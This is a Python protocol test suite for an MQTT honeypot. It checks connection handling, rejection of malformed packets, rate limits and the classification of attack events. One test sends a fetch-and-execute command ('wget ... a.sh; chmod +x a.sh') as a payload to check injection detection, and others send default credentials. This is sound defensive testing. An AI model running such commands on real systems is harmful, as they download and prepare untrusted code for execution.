#!/usr/bin/env python3
"""Protocol tests for the HONEYGUARD MQTT honeypot (host build).

Usage: python3 test_mqtt.py <honeypot-binary> <rate-limited-binary> <repo-root>
Uses only the standard library and raw sockets, so every byte on the wire is
explicit. Events the honeypot would POST to /attacks are read from its stdout
and run through the real backend analyzer.
"""
import json, queue, socket, struct, subprocess, sys, threading, time

PORT = 18830
BIN, BIN_LIMITED, REPO = sys.argv[1], sys.argv[2], sys.argv[3]
sys.path.insert(0, REPO)
from backend.services.analyzer import analyze_attack

events = queue.Queue()
stderr_lines = []
results = []


def start(binary):
    proc = subprocess.Popen([binary], stdout=subprocess.PIPE,
                            stderr=subprocess.PIPE, text=True)
    def pump_out():
        for line in proc.stdout:
            events.put(json.loads(line))       # must be valid JSON
    def pump_err():
        for line in proc.stderr:
            stderr_lines.append(line)
    threading.Thread(target=pump_out, daemon=True).start()
    threading.Thread(target=pump_err, daemon=True).start()
    for _ in range(50):
        try:
            socket.create_connection(("127.0.0.1", PORT), 0.2).close()
            break
        except OSError:
            time.sleep(0.1)
    time.sleep(1.3)          # let the probe connection time out
    drain()
    return proc


def drain():
    out = []
    while True:
        try:
            out.append(events.get_nowait())
        except queue.Empty:
            return out


def next_event(timeout=3.0):
    return events.get(timeout=timeout)


def no_event(wait=0.4):
    time.sleep(wait)
    return events.empty()


def s16(b):
    if isinstance(b, str):
        b = b.encode()
    return struct.pack(">H", len(b)) + b


def varint(n):
    out = b""
    while True:
        d = n % 128
        n //= 128
        out += bytes([d | (0x80 if n else 0)])
        if not n:
            return out


def pkt(header, body=b""):
    return bytes([header]) + varint(len(body)) + body


def connect(client_id="dev1", user=None, password=None, level=4, name="MQTT",
            clean=True, keepalive=60, flags=None, will=None, props=False,
            extra=b""):
    f = (0x02 if clean else 0)
    if will:
        f |= 0x04
    if user is not None:
        f |= 0x80
    if password is not None:
        f |= 0x40
    if flags is not None:
        f = flags
    body = s16(name) + bytes([level, f]) + struct.pack(">H", keepalive)
    if props:
        body += b"\x05\x11\x00\x00\x00\x0a"     # session expiry property
    body += s16(client_id)
    if will:
        if props:
            body += b"\x00"
        body += s16(will[0]) + s16(will[1])
    if user is not None:
        body += s16(user)
    if password is not None:
        body += s16(password)
    return pkt(0x10, body + extra)


def publish(topic, payload=b"", qos=0, pid=1, dup=False, retain=False):
    h = 0x30 | (0x08 if dup else 0) | (qos << 1) | (1 if retain else 0)
    body = s16(topic) + (struct.pack(">H", pid) if qos else b"") + payload
    return pkt(h, body)


def subscribe(filters, pid=7, header=0x82):
    body = struct.pack(">H", pid)
    for f, q in filters:
        body += s16(f) + bytes([q])
    return pkt(header, body)


class Client:
    def __init__(self):
        self.s = socket.create_connection(("127.0.0.1", PORT), 2)
        self.s.settimeout(3)

    def send(self, data):
        self.s.sendall(data)

    def recv(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.s.recv(n - len(buf))
            if not chunk:
                break
            buf += chunk
        return buf

    def closed(self, timeout=3):
        """True if the server closes without sending anything further."""
        self.s.settimeout(timeout)
        try:
            return self.s.recv(1) == b""
        except (ConnectionResetError, BrokenPipeError):
            return True
        except socket.timeout:
            return False

    def close(self):
        self.s.close()


def session(**kw):
    c = Client()
    c.send(connect(**kw))
    assert c.recv(4) == b"\x20\x02\x00\x00", "CONNACK"
    ev = next_event()
    assert ev["method"] == "CONNECT"
    return c, ev


def test(fn):
    drain()
    try:
        fn()
        assert no_event(0.2), "unexpected extra event: %r" % drain()
        results.append((fn.__name__, True, ""))
    except Exception as e:                      # noqa
        results.append((fn.__name__, False, repr(e)))
    return fn


def classify(ev):
    return analyze_attack(ev["protocol"], ev["service"], ev["endpoint"],
                          ev["method"], ev["payload"])


def expect_violation(c, reason, closed=True):
    ev = next_event()
    assert ev["method"] == "MALFORMED" and ev["endpoint"] == "mqtt/violation", ev
    assert ("reason=" + reason) in ev["payload"], ev
    if closed:
        assert c.closed(), "connection should be closed"
    c.close()
    return ev


def run_all():
    @test
    def connect_311_no_credentials_is_not_an_attack():
        c, ev = session()
        assert ev["protocol"] == "MQTT" and ev["service"] == "mqtt"
        assert ev["source_ip"] == "127.0.0.1"
        assert "client_id=dev1" in ev["payload"] and "level=4" in ev["payload"]
        assert "username=" not in ev["payload"] and "password=" not in ev["payload"]
        assert classify(ev) == ("unknown", 10)
        c.close()

    @test
    def connect_with_credentials_is_credential_attempt():
        c, ev = session(user="admin", password="admin")
        assert "username=admin&password=admin" in ev["payload"]
        assert classify(ev) == ("credential_attempt", 60)
        c.close()

    @test
    def connect_31_mqisdp_accepted():
        c, ev = session(name="MQIsdp", level=3)
        assert "level=3" in ev["payload"]
        c.close()

    @test
    def connect_with_will_captured():
        c, ev = session(will=("home/status", "offline"))
        assert "will_topic=home/status&will_msg=offline" in ev["payload"]
        c.close()

    @test
    def connect_empty_client_id_clean_session_accepted():
        c, ev = session(client_id="")
        c.close()

    @test
    def connect_empty_client_id_without_clean_refused():
        c = Client()
        c.send(connect(client_id="", clean=False))
        assert c.recv(4) == b"\x20\x02\x00\x02"
        assert "result=refused_client_id" in next_event()["payload"]
        assert c.closed()

    @test
    def mqtt5_connect_refused_with_v5_connack_but_credentials_captured():
        c = Client()
        c.send(connect(level=5, props=True, user="root", password="toor",
                       will=("w", "x")))
        assert c.recv(5) == b"\x20\x03\x00\x84\x00"
        ev = next_event()
        assert "result=refused_mqtt5_unsupported" in ev["payload"]
        assert "username=root&password=toor" in ev["payload"]
        assert c.closed()

    @test
    def unsupported_level_gets_connack_code_1():
        c = Client()
        c.send(connect(level=6))
        assert c.recv(4) == b"\x20\x02\x00\x01"
        expect_violation(c, "connect_protocol_level")

    @test
    def bad_protocol_name_closed_without_connack():
        c = Client()
        c.send(connect(name="HTTP"))
        expect_violation(c, "connect_protocol_name")

    @test
    def connect_reserved_flag_rejected():
        c = Client()
        c.send(connect(flags=0x03))
        expect_violation(c, "connect_flags")

    @test
    def connect_password_without_username_rejected():
        c = Client()
        c.send(connect(password="x"))
        expect_violation(c, "connect_flags")

    @test
    def connect_will_qos_without_will_rejected():
        c = Client()
        c.send(connect(flags=0x0a))
        expect_violation(c, "connect_flags")

    @test
    def connect_trailing_bytes_rejected():
        c = Client()
        c.send(connect(extra=b"zz"))
        expect_violation(c, "connect_payload")

    @test
    def connect_invalid_utf8_client_id_rejected():
        c = Client()
        c.send(connect(client_id=b"\xc0\xaf"))
        expect_violation(c, "connect_payload")

    @test
    def connect_fixed_header_flags_rejected():
        c = Client()
        c.send(b"\x11" + connect()[1:])
        expect_violation(c, "connect_header")

    @test
    def publish_qos0_reported_and_not_acked():
        c, _ = session()
        c.send(publish("home/door/cmd", b"unlock"))
        ev = next_event()
        assert ev["method"] == "PUBLISH" and ev["endpoint"] == "home/door/cmd"
        assert ev["payload"] == "qos=0&retain=0&len=6&data=unlock"
        assert classify(ev) == ("unknown", 10)
        c.send(b"\xc0\x00")
        assert c.recv(2) == b"\xd0\x00", "only PINGRESP expected on the wire"
        c.close()

    @test
    def publish_qos1_puback():
        c, _ = session()
        c.send(publish("t", b"x", qos=1, pid=0x1234))
        assert c.recv(4) == b"\x40\x02\x12\x34"
        assert next_event()["payload"].startswith("qos=1")
        c.close()

    @test
    def publish_qos2_full_handshake():
        c, _ = session()
        c.send(publish("t", b"x", qos=2, pid=9, dup=True, retain=True))
        assert c.recv(4) == b"\x50\x02\x00\x09"
        assert next_event()["payload"].startswith("qos=2&retain=1")
        c.send(b"\x62\x02\x00\x09")
        assert c.recv(4) == b"\x70\x02\x00\x09"
        c.close()

    @test
    def publish_command_injection_payload_classified():
        c, _ = session()
        c.send(publish("cmd", b"wget http://x/a.sh; chmod +x a.sh"))
        assert classify(next_event()) == ("command_injection_attempt", 90)
        c.close()

    @test
    def publish_binary_payload_escaped_to_valid_json():
        c, _ = session()
        c.send(publish("bin", b'\x00\xff"\\\n' + b"A" * 400))
        ev = next_event()
        assert '\\x00\\xff"\\x5c\\x0a' in ev["payload"]
        assert ev["payload"].endswith("...") and "len=405" in ev["payload"]
        ev["payload"].encode("ascii")
        c.close()

    @test
    def publish_qos3_rejected():
        c, _ = session()
        c.send(pkt(0x36, s16("t") + b"\x00\x01"))
        expect_violation(c, "publish_flags")

    @test
    def publish_qos0_with_dup_rejected():
        c, _ = session()
        c.send(publish("t", b"x", dup=True))
        expect_violation(c, "publish_flags")

    @test
    def publish_wildcard_topic_rejected():
        c, _ = session()
        c.send(publish("a/#", b"x"))
        expect_violation(c, "publish_topic")

    @test
    def publish_invalid_utf8_topic_rejected():
        c, _ = session()
        c.send(publish(b"a\xed\xa0\x80", b"x"))      # UTF-16 surrogate
        expect_violation(c, "publish_topic")

    @test
    def publish_empty_topic_rejected():
        c, _ = session()
        c.send(publish("", b"x"))
        expect_violation(c, "publish_topic")

    @test
    def publish_packet_id_zero_rejected():
        c, _ = session()
        c.send(publish("t", b"x", qos=1, pid=0))
        expect_violation(c, "publish_packet_id")

    @test
    def subscribe_suback_grants_requested_qos():
        c, _ = session()
        c.send(subscribe([("#", 0), ("home/+/temp", 1), ("$SYS/#", 2)]))
        assert c.recv(7) == b"\x90\x05\x00\x07\x00\x01\x02"
        ev = next_event()
        assert ev["method"] == "SUBSCRIBE" and ev["endpoint"] == "#"
        assert ev["payload"] == "filters=#,home/+/temp,$SYS/#"
        c.close()

    @test
    def subscribe_bad_flags_rejected():
        c, _ = session()
        c.send(subscribe([("a", 0)], header=0x80))
        expect_violation(c, "subscription_header")

    @test
    def subscribe_v5_style_options_rejected():
        c, _ = session()
        c.send(subscribe([("a", 0x04)]))            # v5 "No Local" bit
        expect_violation(c, "subscribe_options")

    @test
    def subscribe_bad_wildcards_rejected():
        for bad in ("a/#/b", "a+", "a/b#", "+a/b"):
            c, _ = session()
            c.send(subscribe([(bad, 0)]))
            expect_violation(c, "subscription_filter")

    @test
    def subscribe_without_filters_rejected():
        c, _ = session()
        c.send(pkt(0x82, b"\x00\x01"))
        expect_violation(c, "subscription_header")

    @test
    def unsubscribe_unsuback():
        c, _ = session()
        c.send(pkt(0xa2, b"\x00\x05" + s16("a/b")))
        assert c.recv(4) == b"\xb0\x02\x00\x05"
        c.close()

    @test
    def disconnect_closes_cleanly():
        c, _ = session()
        c.send(b"\xe0\x00")
        assert c.closed()

    @test
    def second_connect_rejected():
        c, _ = session()
        c.send(connect())
        expect_violation(c, "second_connect")

    @test
    def server_only_packet_type_rejected():
        c, _ = session()
        c.send(b"\x20\x02\x00\x00")                 # CONNACK from a client
        expect_violation(c, "unexpected_packet_type")

    @test
    def first_packet_not_connect_reported_with_sample():
        c = Client()
        c.send(publish("t", b"x"))
        ev = next_event()
        assert "reason=not_mqtt" in ev["payload"]
        assert c.closed()

    @test
    def http_request_on_mqtt_port_reported_with_sample():
        c = Client()
        c.send(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
        ev = next_event()
        assert "reason=not_mqtt&data=GET / HTTP/1.1\\x0d\\x0a" in ev["payload"]
        assert c.closed()

    @test
    def silent_connection_reported_as_plain_tcp():
        c = Client()
        ev = next_event(timeout=4)
        assert (ev["endpoint"], ev["method"]) == ("mqtt/connection", "TCP")
        assert classify(ev) == ("unknown", 10)
        assert c.closed()

    @test
    def oversized_packet_rejected_without_reading_it():
        c, _ = session()
        c.send(b"\x30" + varint(200000))
        ev = expect_violation(c, "oversized_packet")
        assert "declared_len=200000" in ev["payload"]

    @test
    def five_byte_remaining_length_rejected():
        c, _ = session()
        c.send(b"\x30\xff\xff\xff\xff\x7f")
        expect_violation(c, "remaining_length")

    @test
    def truncated_packet_times_out():
        c, _ = session()
        c.send(b"\x30\x0a\x00\x01t")
        expect_violation(c, "truncated_packet", closed=False)

    @test
    def slow_drip_cannot_hold_the_listener():
        c = Client()
        c.send(connect()[:6])
        t0 = time.time()
        assert c.closed(timeout=6)
        assert time.time() - t0 < 4
        assert "reason=truncated_packet" in next_event()["payload"]

    @test
    def idle_session_is_dropped():
        c, _ = session(keepalive=0)
        t0 = time.time()
        assert c.closed(timeout=6)
        assert time.time() - t0 < 4

    @test
    def per_session_event_cap():
        c, _ = session()
        for i in range(12):
            c.send(publish("flood/%d" % i, b"x", qos=1, pid=i + 1))
            assert c.recv(4)[0] == 0x40             # still acked
        time.sleep(0.5)
        assert len(drain()) == 5                    # 6 per session incl. CONNECT
        c.close()

    @test
    def events_fit_backend_schema():
        c, _ = session(client_id="c" * 300, user="u" * 300, password="p" * 300)
        c.send(publish("t" * 300, b"d" * 900))
        ev = next_event()
        assert len(ev["endpoint"]) <= 255 and len(ev["method"]) <= 20
        assert len(ev["payload"]) < 640
        c.close()

    @test
    def still_serving_after_all_abuse():
        c, _ = session()
        c.send(b"\xc0\x00")
        assert c.recv(2) == b"\xd0\x00"
        c.close()


proc = start(BIN)
run_all()
proc.kill()
time.sleep(0.3)

# Global rate limit: binary built with a limit of 3 events per window.
drain()
proc = start(BIN_LIMITED)
drain()
sent = 0
for i in range(8):
    c = Client()
    c.send(connect(client_id="r%d" % i))
    c.recv(4)
    c.close()
    sent += 1
time.sleep(1.0)
got = len(drain())
# The readiness probe in start() consumed one slot of the three.
results.append(("global_rate_limit", got <= 3 and got >= 2,
                "sent %d sessions, %d events reported" % (sent, got)))
proc.kill()
time.sleep(0.3)

bad = [l for l in stderr_lines if "AddressSanitizer" in l or "runtime error" in l]
results.append(("no_sanitizer_findings", not bad, "".join(bad[:5])))

failed = [r for r in results if not r[1]]
for name, ok, info in results:
    print("%s  %s%s" % ("PASS" if ok else "FAIL", name, ("  " + info) if info else ""))
print("\n%d passed, %d failed" % (len(results) - len(failed), len(failed)))
sys.exit(1 if failed else 0)
